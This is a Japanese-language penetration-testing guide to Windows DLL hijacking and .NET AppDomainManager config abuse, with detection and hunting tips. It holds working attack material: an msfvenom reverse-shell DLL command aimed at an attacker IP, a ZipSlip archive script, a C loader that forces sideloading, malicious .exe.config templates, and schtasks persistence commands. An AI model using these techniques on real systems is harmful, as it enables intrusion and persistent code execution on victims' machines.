# <span class="translation-source-anchor" id="dll-hijacking"></span>DLLハイジャック

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本情報

DLLハイジャックとは、信頼されたアプリケーションを操作して、悪意のあるDLLを読み込ませる手法です。この用語には、**DLLスプーフィング、インジェクション、サイドローディング**など、複数の手法が含まれます。主にコード実行や永続化に利用され、権限昇格に使われることは比較的まれです。ここでは権限昇格に焦点を当てていますが、ハイジャックの手法は目的が異なっても変わりません。

### <span class="translation-source-anchor" id="common-techniques"></span>一般的な手法

DLLハイジャックにはいくつかの手法があり、それぞれの有効性はアプリケーションのDLL読み込み方法によって異なります。<sup>[[4]](#references)</sup>

1. **DLLの置き換え**：正規のDLLを悪意のあるDLLに差し替える手法です。DLLプロキシを使用して、元のDLLの機能を維持することもできます。
2. **DLL検索順序ハイジャック**：正規のDLLよりも先に検索されるパスに悪意のあるDLLを配置し、アプリケーションの検索順序を悪用する手法です。
3. **ファントムDLLハイジャック**：存在しない必須DLLだと思わせて、アプリケーションに読み込ませる悪意のあるDLLを作成する手法です。
4. **DLLリダイレクト**：`%PATH%`や`.exe.manifest`／`.exe.local`ファイルなどの検索設定を変更し、アプリケーションが悪意のあるDLLを読み込むよう誘導する手法です。
5. **WinSxS DLLの置き換え**：WinSxSディレクトリ内の正規DLLを悪意のあるDLLに差し替える手法で、DLLサイドローディングと関連付けられることがよくあります。
6. **相対パスDLLハイジャック**：コピーしたアプリケーションとともに、ユーザーが制御できるディレクトリに悪意のあるDLLを配置する手法です。バイナリプロキシ実行の手法に似ています。

アプリケーションが**独自のDLLローダー**を実装している場合もあります。権限の高いプロセスが`Libraries`や`Plugins`などの子ディレクトリを列挙し、通常のWindows DLL検索順序とは無関係に、選択したDLLをヘルパーに渡すことがあります。別のアカウントがそのディレクトリにファイルを作成できる場合は、調査の手掛かりとして扱ってください。プロセスの実行主体、ディレクトリに実際に適用されるACL、ファイルの選択規則、および到達可能な読み込み処理を確認します。実行ファイルの隣にあるディレクトリが書き込み可能であっても、プロセスがそこからDLLを読み込むことの証明にはなりません。

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>インストール後のPEインポート追加

従来のサイドローディングでは、信頼されたPEを変更せずにDLL名の解決を乗っ取ります。一方、**インポート追加**では、信頼されたプログラムによってすでに読み込まれているPEを変更します。攻撃者は、攻撃者が制御するDLLのインポート記述子と、関連する検索テーブル／IATエントリを追加します。Windowsがその依存関係を再帰的に解決すると、追加されたDLLがマッピングされ、通常は正規のプロセス内で初期化コードが実行されます。これはディスク上のPEを変更するものであり、実行時フックによって稼働中のIAT関数ポインターを置き換える操作とは異なります。<sup>[[31]](#references)[[32]](#references)</sup>

変更対象のPEは、ユーザーやタスクスケジューラが起動する実行ファイルではなく、中間にあるベンダー製DLLの場合もあります。再利用可能な手順は次のとおりです。<sup>[[32]](#references)</sup>

1. 正規の実行ファイルとその依存ファイルを、攻撃者が制御するディレクトリにコピーします。
2. 依存ファイルのインポート構造を改変して悪意のあるDLLを参照させつつ、その依存ファイルが期待されるエクスポートと通常の動作を維持します。
3. 正規の実行ファイルを起動する自動実行またはスケジュールタスクを設定します。ローダーは改変された依存ファイルをマップし、その後、新たにインポートされたDLLをマップします。タスクの列挙については、[Autorunsによる権限昇格](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks)を参照してください。
4. `DllMain`内で負荷の高い処理を行わないでください。確認されたローダーはワーカースレッドを作成し、そこで段階的な復号を続行しました。

ベンダーのパッケージがクリーンで、インポートの改変がインストール後に行われる場合、これはベンダー側のサプライチェーン侵害とは異なります。ホストEXEだけでなく、ステージング用ディレクトリ内のすべてのモジュールをトリアージしてください。依存ファイルのインポート一覧とハッシュを既知の正常なインストール環境と比較し、署名を検証し、`C:\ProgramData`のような予期しない書き込み可能な場所から起動されるベンダーのバイナリを調査してください。そのようなディレクトリ内にコピーされたクラッシュレポーターやアップデーターを指すスケジュールタスクは、特に有用な調査の手掛かりです。<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManagerハイジャック（`<exe>.config` + 攻撃者のアセンブリ）

信頼された **.NET Framework**プロセスに攻撃者のコードを読み込ませる方法は、従来型のDLLサイドローディングだけではありません。対象の実行ファイルが**マネージド**アプリケーションの場合、CLRは実行ファイル名に基づく**アプリケーション構成ファイル**（例：`Setup.exe.config`）も参照します。このファイルでは、カスタム**AppDomainManager**を定義できます。構成ファイルがEXEと同じ場所に置かれた攻撃者制御のアセンブリを指定すると、CLRは**アプリケーションの通常のコードパスより前に**そのアセンブリを読み込み、信頼されたプロセス内で実行します。<sup>[[24]](#references)</sup>

Microsoftの.NET Framework構成スキーマによると、カスタムマネージャーを使用するには`<appDomainManagerAssembly>`と`<appDomainManagerType>`の両方が必要です。<sup>[[16]](#references)[[17]](#references)</sup>

最小構成の構成ファイル：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

最小構成のマネージャー：

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

実践的な注意点：
- これは **.NET Framework固有**の手法です。Win32のDLL検索順序ではなく、CLRの構成解析に依存します。
- ホストは実際に**マネージドEXE**である必要があります。簡易トリアージには、`sigcheck -m target.exe`、`corflags target.exe`を使うか、PEメタデータの**CLR Runtime Header**を確認してください。
- 構成ファイル名は実行ファイル名と完全に一致する必要があり（`<binary>.config`）、通常は**EXEと同じ場所**にあります。
- これは**Microsoftやベンダーの署名付きバイナリ**に対して有効です。信頼されたEXEには手を加えず、悪意のあるマネージドアセンブリをプロセス内で実行できます。
- 書き込み可能なインストーラー／更新ディレクトリをすでに確保している場合、AppDomainManagerハイジャックを**第1段階**として使い、その後の段階では従来型のDLLサイドローディングやリフレクティブローディングを利用できます。

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>構成ファイルのガジェットとして使う署名付きAppDomainManager型

前述の一般的なAppDomainManager構成ハイジャックでは、攻撃者のアセンブリを指定します。別の.NET Frameworkの手法では、ホストと同じ場所に配置するか、その他の方法で解決可能にした**署名付きアセンブリ**を使います。このアセンブリのマネージャー型は、攻撃者が制御するサイドカーデータを読み取ります。攻撃者は引き続き、マネージドホストに隣接する`.exe.config`と二次ファイルを制御する必要があります。選択したアセンブリに署名があっても、その構成入力が安全になるわけではありません。構成ファイルを使う仕組みは確立されたAppDomainManagerの動作ですが、以下の署名付き型の連鎖はNetamLoaderの分析で確認されました。<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

このチェーンでは、構成によって `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` が `Microsoft.HostIntegration.Connectors` から選択されます。初期化時に、アプリケーションディレクトリ内の `fabric.config` が検索されます。`customType` エントリで `System.Resources.ResXResourceSet` を指定し、コンストラクター引数として `Resources.resx` を渡すことで、攻撃者が作成したマネージャー DLL を同梱せずにリソースパーサーへ到達します。これには、AppFabric 関連の署名付きアセンブリと指定されたフレームワーククラスがターゲット上で解決できる必要があります。すべてのマネージド EXE に共通する性質ではありません。<sup>[[35]](#references)</sup> 構成済みの AppDomainManager にはフルトラストのアプリケーションも必要です。そうでなければ、CLR は `TypeLoadException` をスローします。<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` の内容は単なるデータファイルではなく、デシリアライズのシンクです。[RESX から BinaryFormatter および XAML へ](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)を参照してください。報告された段階では、XAML ローダーは**ホストのコマンドライン全体を小文字化したもの**の SHA-256 ハッシュから AES キーも導出し、デコードされた blob の先頭 16 バイトを IV として使用していました。そのため、異なるコマンドラインでファイルを再実行すると、次の XAML が読み込まれる前に復号に失敗します。<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>ダウンローダー兼スケジュールタスクのブートストラップとしての AppDomainManager

実際の侵入パターンでは、信頼できるマネージド EXE に、悪意のある `*.config` と、**小規模なブートストラッパー**としてのみ機能する悪意のある AppDomainManager DLL の両方を組み合わせます。<sup>[[25]](#references)</sup>

1. ユーザーが、`%USERPROFILE%\Downloads` など、もっともらしい場所から署名済みの .NET インストーラーまたはアップデーターを起動します。
2. 隣接する構成ファイルにより、正規のアプリケーションロジックが開始する**前に**、CLR が攻撃者のアセンブリを読み込みます。
3. 悪意のあるマネージャーは**パスゲート**を実行します（たとえば、ホスト EXE が `Downloads` から実行されている場合にのみ処理を続行し、第 2 段階は `%LOCALAPPDATA%` から実行される場合にのみ許可します）。
4. チェックに通ると、`%LOCALAPPDATA%\PerfWatson2.exe` など、ユーザーが書き込み可能なパスに本物のペイロードをダウンロードし、スケジュールタスクで永続化を設定します。

この亜種が重要な理由：
- 署名済みのホスト EXE は変更されないため、メインバイナリのハッシュだけを確認するトリアージでは侵害を見逃す可能性があります。
- 単純な**パスベースの解析対策**はよく見られます。ZIP/EXE/DLL の 3 点セットをデスクトップ、Temp、またはサンドボックスのパスに移動すると、意図的にチェーンが破損することがあります。
- 第 1 段階の AppDomainManager DLL は小さく目立たないままにしておき、実際のインプラントを後から取得できます。

このパターンでよく見られる、最小限の永続化の例：

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` は、そのユーザー／セッションで**利用可能な最高レベル**を意味します。それ自体で SYSTEM への昇格が保証されるわけではありません。
- この手法は、従来型の DLL 不在時の検索順序ハイジャックというより、**.NET 構成ファイルの悪用による実行／永続化**として分類するのが適切な場合が多いものの、攻撃者は両方を頻繁に連鎖させます。

検出の手掛かり：
- **ZIP の展開先**、`Downloads`、`%TEMP%`、その他のユーザーが書き込み可能なフォルダーから起動された署名済み .NET 実行ファイルで、**同じ場所に配置された** `<exe>.config`
- アクションの実行先が`%LOCALAPPDATA%`、`%APPDATA%`、または`Downloads`内にあり、名前がブラウザーやベンダーのアップデーターを装っている新しいスケジュールタスク。
- 短時間だけ実行される管理対象のブートストラッププロセス。別のEXEをすぐにダウンロードし、その後`schtasks.exe`を起動します。
- 実行ファイルのパスが想定されるユーザープロファイルディレクトリと一致しない場合、早期に終了するサンプル。

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>既存のスケジュールタスクを乗っ取り、サイドローディングチェーンを再起動する

永続化を調査する際は、**新しいタスクの作成**だけを探してはいけません。一部の侵入グループは、正規のインストーラーが**通常のアップデータータスク**を作成するのを待ってから、**タスクのアクションを書き換え**ます。これにより、既存の名前、作成者、トリガーはそのまま残り、防御側には見慣れたものに見えます。

再利用可能なワークフロー：
1. 正規のソフトウェアをインストールまたは実行し、通常作成されるタスクを特定します。
2. タスクXMLをエクスポートし、現在の`<Exec><Command>` / `<Arguments>`の値を記録します。<sup>[[23]](#references)</sup>
3. アクションのみを置き換え、ユーザーが書き込み可能なステージングディレクトリから**信頼できるホストEXE**を起動するようにします。このEXEが、サイドローディングまたはAppDomain読み込みによって本物のペイロードを読み込みます。
4. 目立つ永続化アーティファクトを新たに作成するのではなく、同じタスク名で再登録します。

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

よりステルス性が高い理由：
- タスク名は正規のものに見える場合があります（たとえば、ベンダーのアップデーターなど）。
- **タスク スケジューラ サービス**がタスクを起動するため、親プロセスや祖先プロセスの検証では、`explorer.exe`ではなく、想定どおりのスケジューリングチェーンが確認されることがよくあります。
- **新しいタスク名**だけを探すDFIRチームは、登録自体は以前から存在していても、アクションの実行先が`%LOCALAPPDATA%`、`%APPDATA%`、または攻撃者が制御する別のパスに変わっているタスクを見逃す可能性があります。

迅速なハンティングの手がかり：
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*`のXMLと`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*`メタデータをベースラインと比較します。
- **ベンダー製に見えるアップデータータスク**が**ユーザー書き込み可能なディレクトリ**から実行された場合や、同じ場所にある`*.config`ファイルを伴う.NET EXEを起動した場合にアラートを出します。

> [!TIP]
> HTMLステージング、AES-CTR設定、.NETインプラントをDLLサイドローディングに重ねる、手順ごとのチェーンについては、以下のワークフローを確認してください。

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>サイドロードされたステージをサービスのコマンドラインにバインドする

サイドロードされるDLLは、想定されたホストEXEとDLLの名前だけでなく、ほかの条件を必要とする場合があります。Mandiantは、ペイロードの復号をコマンドライン引数とホスト実行ファイル名に結び付けるローダーについて説明しています。<sup>[[33]](#references)</sup>後のサービスを利用したチェーンでは、コピーされた正規のホストが、隣接する`mscoree.dll`を読み込み、このDLLは`LockClrVersion`をエクスポートし、サービス引数とホスト実行ファイルのベース名からAES-128キーを導出した後にのみ、埋め込みステージを復号しました。各入力は16バイトに切り詰められるか、NULバイトで16バイトまでパディングされます。バイト単位で算出されるキーは`argument XOR embedded_key XOR executable_basename`で、その後ペイロードはパディングなしのAES-CBCで復号されました。ホストの名前を変更するか、想定された引数を付けずに起動するとキーが変わり、DLL自体は読み込まれても、このステージを復号できなくなります。このバリアントを再現または分析する際は、コマンドライン引数とベース名を正確に保持してください。<sup>[[34]](#references)</sup>

これは**通常のDLLサイドローディングに重ねられたペイロードゲート**であり、新たなDLL検索順序のルールでも、それ自体で権限昇格を実現する手段でもありません。最終的な権限レベルは、サービスのセキュリティコンテキストによって決まります。[GitHubのイシュー／ファイルを使ったC2ワークフロー](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md)では、後続の通信方法が別途説明されています。<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>不足しているDLLの検出

システム内の不足しているDLLを見つける最も一般的な方法は、Sysinternalsの[Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon)を実行し、**次の2つのフィルターを** **設定する**ことです。

![一般的な手法 - 不足しているDLLの検出：システム内の不足しているDLLを見つける最も一般的な方法は、SysinternalsのProcmonを実行し、次の2つのフィルターを設定することです](<../../../images/image (961).png>)

![一般的な手法 - 不足しているDLLの検出：システム内の不足しているDLLを見つける最も一般的な方法は、SysinternalsのProcmonを実行し、次の2つのフィルターを設定することです](<../../../images/image (230).png>)

そして、**ファイルシステムのアクティビティ**だけを表示します。

![一般的な手法 - 不足しているDLLの検出：そして、ファイルシステムのアクティビティだけを表示します](<../../../images/image (153).png>)

**一般的に不足しているDLL**を探す場合は、数**秒間**この状態で実行し続けます。**そのままにしておきます**。\
**特定の実行ファイルで不足しているDLL**を探す場合は、**「Process Name」「contains」`<exec name>`** などのフィルターを追加して実行し、イベントのキャプチャを停止します。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>不足しているDLLの悪用

権限を昇格させるには、書き込み可能な場所から**特権プロセスが読み込もうとするDLL**を探します。正規のDLLが格納されているディレクトリより先に検索されるディレクトリを制御できる場合や、要求されたDLLが存在せず、検索対象ディレクトリのいずれかに書き込める場合に、この状況が発生する可能性があります。

### <span class="translation-source-anchor" id="dll-search-order"></span>DLLの検索順序

[**Microsoftのドキュメント**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **内では** **DLLが具体的にどのように読み込まれるかを確認できます。**

**Windowsアプリケーション**は、所定の順序に従って**あらかじめ定義された検索パス**を検索し、DLLを探します。悪意のあるDLLをこれらのディレクトリのいずれかに意図的に配置し、正規のDLLより先に読み込ませることで、DLLハイジャックが発生します。これを防ぐには、アプリケーションが必要なDLLを参照する際に絶対パスを使用するようにします。

以下に、**32ビットシステムでのDLL検索順序**を示します。

1. アプリケーションが読み込まれたディレクトリ。
2. システムディレクトリ。このディレクトリのパスを取得するには、[**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya)関数を使用します。(_C:\Windows\System32_)
3. 16ビットシステムディレクトリ。このディレクトリのパスを取得する関数はありませんが、検索対象となります。(_C:\Windows\System_)
4. Windowsディレクトリ。このディレクトリのパスを取得するには、[**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya)関数を使用します。
   1. (_C:\Windows_)
5. 現在のディレクトリ。
6. PATH環境変数に列挙されているディレクトリ。なお、**App Paths**レジストリキーで指定されたアプリケーションごとのパスは含まれません。DLL検索パスの計算時に**App Paths**キーは使用されません。

これは、**SafeDllSearchMode**が有効な場合の**既定**の検索順序です。無効にすると、カレントディレクトリが2番目に繰り上がります。この機能を無効にするには、**HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode**レジストリ値を作成し、0に設定します（既定では有効）。

[**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa)関数が**LOAD_WITH_ALTERED_SEARCH_PATH**を指定して呼び出されると、検索は**LoadLibraryEx**が読み込む実行可能モジュールのディレクトリから始まります。

最後に、DLLは名前ではなく絶対パスで読み込むこともできます。その場合、WindowsはDLL本体についてはそのパスのみを検索します。名前で要求された依存ファイルは、引き続き該当する検索順序に従います。

検索順序を変更する方法はほかにもありますが、ここでは説明しません。

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>任意ファイル書き込みを利用した、DLL欠落を狙うハイジャック

**関連手法：** [特権による修復処理を狙った、oplockで制御するマウントポイントの切り替え](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation)。

1. **ProcMon**のフィルター（`Process Name` = 対象のEXE、`Path`の末尾が`.dll`、`Result` = `NAME NOT FOUND`）を使い、プロセスが検索しても見つからないDLL名を収集します。<sup>[[14]](#references)</sup>
2. バイナリが**スケジュールまたはサービス**として実行されている場合、該当する名前のDLLを**アプリケーションディレクトリ**（検索順序のエントリ #1）に置けば、次回の実行時に読み込まれます。ある.NETスキャナーの事例では、実際のコピーを`C:\Program Files\dotnet\fxr\...`から読み込む前に、プロセスは`C:\samples\app\`で`hostfxr.dll`を探していました。
3. 任意のエクスポート関数を含むペイロードDLL（リバースシェルなど）を作成します：`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`。
4. プリミティブが**ZipSlip形式の任意ファイル書き込み**の場合は、ZIPエントリが展開先ディレクトリから逸脱してDLLがアプリケーションフォルダーに配置されるように作成します：

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. 監視対象の受信フォルダーまたは共有フォルダーにアーカイブを配置します。スケジュールされたタスクがプロセスを再起動すると、悪意のあるDLLが読み込まれ、サービスアカウントの権限でコードが実行されます。

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>設定を利用してDLLサイドロード用ディレクトリに配置する

リモートから取得する**アセット設定**は、実行ファイルの更新マニフェストだけでなく、クライアントがダウンロードしたファイルを保存する場所を決めることもあります。影響を受けるWindows版Sogou入力メソッドの16.10より前のリリースでは、`SGTool.exe --appid=scdreg -update`が、ブランド辞書のアイコン設定をHTTP経由で取得していました。応答には`SGTool.exe`に埋め込まれた鍵とIVを使うAES-256-CBCが使用されていたため、暗号化によってサーバーが認証されることはありませんでした。DNS解決またはHTTP応答を制御できる攻撃者は、差し替えた暗号化設定を送信できました。ダウンロードURL、対応する`md5`値、`icon`の保存先フィールドをまとめて変更できました。チェックサムが検証したのは攻撃者が選んだファイルであり、ベンダー由来であることではありません。<sup>[[36]](#references)</sup>

**設定フィールド → 保存ファイル → 実行のトリガー**の流れを追跡します。この事例では、偽造されたアイコン項目によって、署名済み実行ファイルが`\SogouInput\Components\SogouComMgr.exe`として、DLLが`\SogouInput\Components\libcef.dll`として保存されました。後続のコンポーネントのインストールまたは読み込みによって、置き換えられたマネージャーが起動し、隣接するDLLを読み込みます。あるいは、正規のマネージャーが `\Components\biz_center\<version_number>\` バージョン付きディレクトリからステージングされたヘルパー実行ファイルを起動し、`-invoke BizCenterComBundle BizCenterCom` の処理時に、そのヘルパーが隣接するDLLをサイドロードすることもあります。この2つの経路は同時には利用できません。1つ目の方法では、2つ目に必要なマネージャーを置き換えるためです。どちらもアプリケーションに支障をきたす可能性があり、新しいコンポーネントのバージョンによってステージングされたバージョン付きディレクトリが回避されることもあります。実行はコンポーネントのコンテキストで行われ、必ずしも昇格された権限で行われるわけではありません。関連する、認証不要のメタデータ／チェックサムの境界については、[自動アップデーターの乗っ取り](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system)を参照してください。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath によるサイドローディングの強制

新しく作成するプロセスのDLL検索パスに確実に影響を与える高度な方法として、ntdllのネイティブAPIでプロセスを作成する際に、RTL_USER_PROCESS_PARAMETERSのDllPathフィールドを設定する方法があります。ここに攻撃者が制御するディレクトリを指定すると、名前でインポートDLLを解決する（絶対パスを使わず、安全な読み込みフラグも使わない）対象プロセスに、そのディレクトリから悪意のあるDLLを強制的に読み込ませることができます。

重要なポイント
- RtlCreateProcessParametersExでプロセスパラメーターを構築し、制御下にあるフォルダー（たとえばドロッパー／アンパッカーが置かれているディレクトリ）を指すカスタムのDllPathを指定します。
- RtlCreateUserProcessでプロセスを作成します。対象バイナリがDLLを名前で解決するとき、ローダーは解決時に指定されたDllPathを参照するため、悪意のあるDLLが対象のEXEと同じ場所になくても、確実にサイドロードできます。

Notes/limitations
- これは作成される子プロセスに影響します。現在のプロセスにのみ影響するSetDllDirectoryとは異なります。
- 対象は、DLLを名前でインポートするか、LoadLibraryを使って読み込む必要があります（絶対パスを使わず、LOAD_LIBRARY_SEARCH_SYSTEM32やSetDefaultDllDirectoriesも使用しないこと）。
- KnownDLLsやハードコードされた絶対パスは乗っ取れません。転送されたエクスポートやSxSによって優先順位が変わる場合があります。

最小限のCの例（ntdll、ワイド文字列、エラー処理は簡略化）：

<details>
<summary>完全なCの例：RTL_USER_PROCESS_PARAMETERS.DllPathによるDLLサイドローディングの強制</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

運用上の使用例
- 必要な関数をエクスポートする（または実際のDLLにプロキシする）悪意のあるxmllite.dllを、DllPathディレクトリに配置します。
- 上記の手法を使って、名前でxmllite.dllを検索することが分かっている署名済みバイナリを起動します。ローダーは指定されたDllPathを介してインポートを解決し、DLLをサイドロードします。

この手法は、複数段階のサイドローディングチェーンを実現するために実環境で確認されています。最初のランチャーがヘルパーDLLをドロップし、そのヘルパーがカスタムのDllPathを指定して、乗っ取り可能なMicrosoft署名済みバイナリを起動し、ステージングディレクトリから攻撃者のDLLを強制的に読み込ませます。<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>.NET AppDomainManagerの `.exe.config` を介した乗っ取り

**.NET Framework** を対象とする場合、アプリケーションに隣接する **`.exe.config`** ファイルを悪用すれば、メモリにパッチを適用せずに **`Main()` の実行前**にサイドローディングできます。攻撃者はWin32のDLL検索順序だけに頼るのではなく、正規の.NET EXEを、悪意のある構成ファイルおよび攻撃者が制御する1つ以上のアセンブリと同じ場所に配置します。

チェーンの仕組み：<sup>[[15]](#references)[[22]](#references)</sup>
1. ホストEXEが起動し、**CLRが`<exe>.config`を読み込みます。**
2. 構成によって **`<appDomainManagerAssembly>`** と **`<appDomainManagerType>`** が設定され、ランタイムが攻撃者に制御された`AppDomainManager`をインスタンス化します。
3. 悪意のあるマネージャーは、信頼されたホストプロセス内で **`Main()`より前の実行**を得ます。
4. 同じ構成により、CLRにローカルアセンブリ（例：`InitInstall.dll`、`Updater.dll`、`uevmonitor.dll`）を優先して解決させることができ、インラインパッチを適用せずにランタイムの検証やテレメトリを弱めることもできます。

キャンペーンで見られるパターン（ディレクティブやCLRのバージョンによって、正確な入れ子構造は異なる場合があります）：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

これが有効な理由：
- **`<probing privatePath="."/>`** により、アセンブリの解決先がアプリケーションディレクトリ内に限定され、フォルダーが予測可能なサイドローディングの攻撃面になります。<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** により、正規のアプリケーションロジックが実行される前のCLR初期化中に、攻撃者のコードへ実行を移せます。<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** により、フルトラストアプリが、強名の検証エラーを起こさずに、署名されていないアセンブリや改ざんされたアセンブリを読み込める場合があります。<sup>[[19]](#references)</sup>
